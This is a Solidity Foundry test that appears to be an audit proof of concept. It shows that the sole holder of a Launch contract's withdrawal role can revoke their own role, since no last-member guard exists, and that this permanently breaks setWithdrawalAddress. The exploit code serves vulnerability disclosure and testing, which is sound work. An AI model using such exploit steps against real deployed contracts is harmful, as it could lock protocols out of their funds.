// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L04_r1 is ExhibitHarness {
    address constant WITHDRAWAL = address(4);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(WITHDRAWAL);
        _protocol(address(launch));

        bytes32 role = launch.WITHDRAWAL_ROLE();

        // Probe before: sole withdrawal role member can update withdrawal address
        bytes memory dataBefore = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xBEEF));
        vm.startPrank(WITHDRAWAL);
        bool okBefore = _probe("setWithdrawalAddress", address(launch), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "legit op should succeed before attack");

        // Attack: sole member revokes their own role (no last-member guard)
        vm.prank(WITHDRAWAL);
        launch.revokeRole(role, WITHDRAWAL);

        // Role is now empty
        assertEq(launch.getRoleMemberCount(role), 0, "role should be empty");

        // Probe after: fresh legitimate operation now reverts
        bytes memory dataAfter = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xCAFE));
        vm.startPrank(WITHDRAWAL);
        bool okAfter = _probe("setWithdrawalAddress", address(launch), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "legit op should revert after attack");
    }
}
